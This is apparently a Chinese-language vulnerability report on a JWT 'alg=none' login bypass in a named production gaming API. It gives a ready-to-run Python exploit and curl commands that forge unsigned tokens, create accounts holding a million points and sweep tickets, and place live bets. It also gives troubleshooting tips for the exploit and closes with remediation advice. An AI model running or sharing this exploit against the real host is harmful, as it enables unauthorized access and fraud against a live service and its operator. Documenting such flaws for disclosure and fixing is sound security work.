# 现象
`POST /platforms/example/login` 只做 jwt.decode、不验签：提交 header {"alg":"none","typ":"JWT"} + payload {"uid":"<任意值>","currency":"POINTS"} + 空签名即 HTTP 200，服务端按 uid 创建/登录持久玩家，返回正式 HS256 sessionToken（platformCode=example），账户初始 1,000,000 POINTS + 1,000,000 SWEEP_TICKETS；用该 token 可 GET /platforms/example/users/{userId}/accounts、POST /platforms/example/games/statefulGames/start 实际以 SWEEP_TICKETS 开局。

# 判据（对照必做）
- alg=none 未签名 → 200 且回 sessionToken；
- 同 payload alg=HS256 + 伪造签名 → 400 {"error":{"message":"cannot login user"}}（说明不是任意伪造都放行，差异点是 alg=none）；
- 空 token → 400 token must be non-empty string。

# 影响边界（实测）
- api.production.rgs.rubygames.tech 与 api.dev/test/staging.rgs.rubygames.tech 同构。
- 生产 /platforms/peakplay/login 对同一 alg=none token 返回 400 cannot login user；alg=none token 直接作 Bearer 访问 /platforms/peakplay/* 与 example 的 /admins /bets 均 401（玩家/运营路由自行验签）。
- example 租户下 /redemptions /transactions 均 404，未发现 SWEEP_TICKETS 提现/兑换路径；externalUserId 在 example 租户为独立映射，不能接管 peakplay 真实玩家。
- 结论：生产 example 演示租户的匿名认证绕过 + 无限资金铸造/开局，未穿透到 peakplay 真钱与 operator 权限。

# 利用脚本（Python requests，trust_env=False）
```python
import base64,json,requests
b=lambda d: base64.urlsafe_b64encode(d).rstrip(b'=').decode()
H=b(json.dumps({"alg":"none","typ":"JWT"},separators=(',',':')).encode())
P=b(json.dumps({"uid":"<任意 uuid>","currency":"POINTS"},separators=(',',':')).encode())
tok=H+'.'+P+'.'
S=requests.Session(); S.trust_env=False
base="https://api.production.rgs.rubygames.tech"
r=S.post(base+"/platforms/example/login",
         json={"token":tok,"currency":"POINTS","gameCode":"paddys-cauldron-chaos"},timeout=25)
st=r.json()["sessionToken"]; uid=r.json()["userId"]
print(S.get(f"{base}/platforms/example/users/{uid}/accounts?currency=POINTS",
            headers={"Authorization":"Bearer "+st}).text)
```

# 原始请求细节（curl 等价）
```bash
# 1) 登录（注意 token 末尾的 '.'）
curl -sS --noproxy '*' -X POST https://api.production.rgs.rubygames.tech/platforms/example/login \
  -H 'Content-Type: application/json' \
  -d '{"token":"<alg=none JWT>","currency":"POINTS","gameCode":"paddys-cauldron-chaos"}'

# 2) 会话验证
curl -sS --noproxy '*' "https://api.production.rgs.rubygames.tech/platforms/example/users/<userId>/accounts?currency=POINTS" \
  -H "Authorization: Bearer <sessionToken>"

# 3) 实际下单（余额 1000000 → 999990）
curl -sS --noproxy '*' -X POST https://api.production.rgs.rubygames.tech/platforms/example/games/statefulGames/start \
  -H "Authorization: Bearer <sessionToken>" -H 'Content-Type: application/json' \
  -d '{"gameCode":"paddys-cauldron-chaos","config":"easy","bets":[{"betAmount":10,"currency":"SWEEP_TICKETS"}]}'
```

# 失败常见原因
- 系统代理污染：requests 未设 trust_env=False / curl 未 --noproxy '*'，拿到代理 5xx 页而非目标响应。
- JWT 构造错误：header 必须是低层 JSON、第三段为空但**末尾的点不能省**；payload 的 uid 为空或类型不对 → 400。
- 误判：只测 HS256 伪造签名得 400 就下结论"不可绕过"——本漏洞的差异点正是 alg=none 被 jwt.decode 放行。

# 修复建议
1. 登录端点用 jwt.verify(token, key, {algorithms:["HS256"]})，显式拒绝 alg=none 与算法混淆。
2. 生产环境下线 platformCode=example 演示租户，或限制内网/白名单并禁用自动建号与初始余额。
3. 新用户初始余额由服务端按租户配置，演示与真钱租户 signup 逻辑隔离。
4. 审计/告警 platformCode=example 的异常登录量与批量建号。
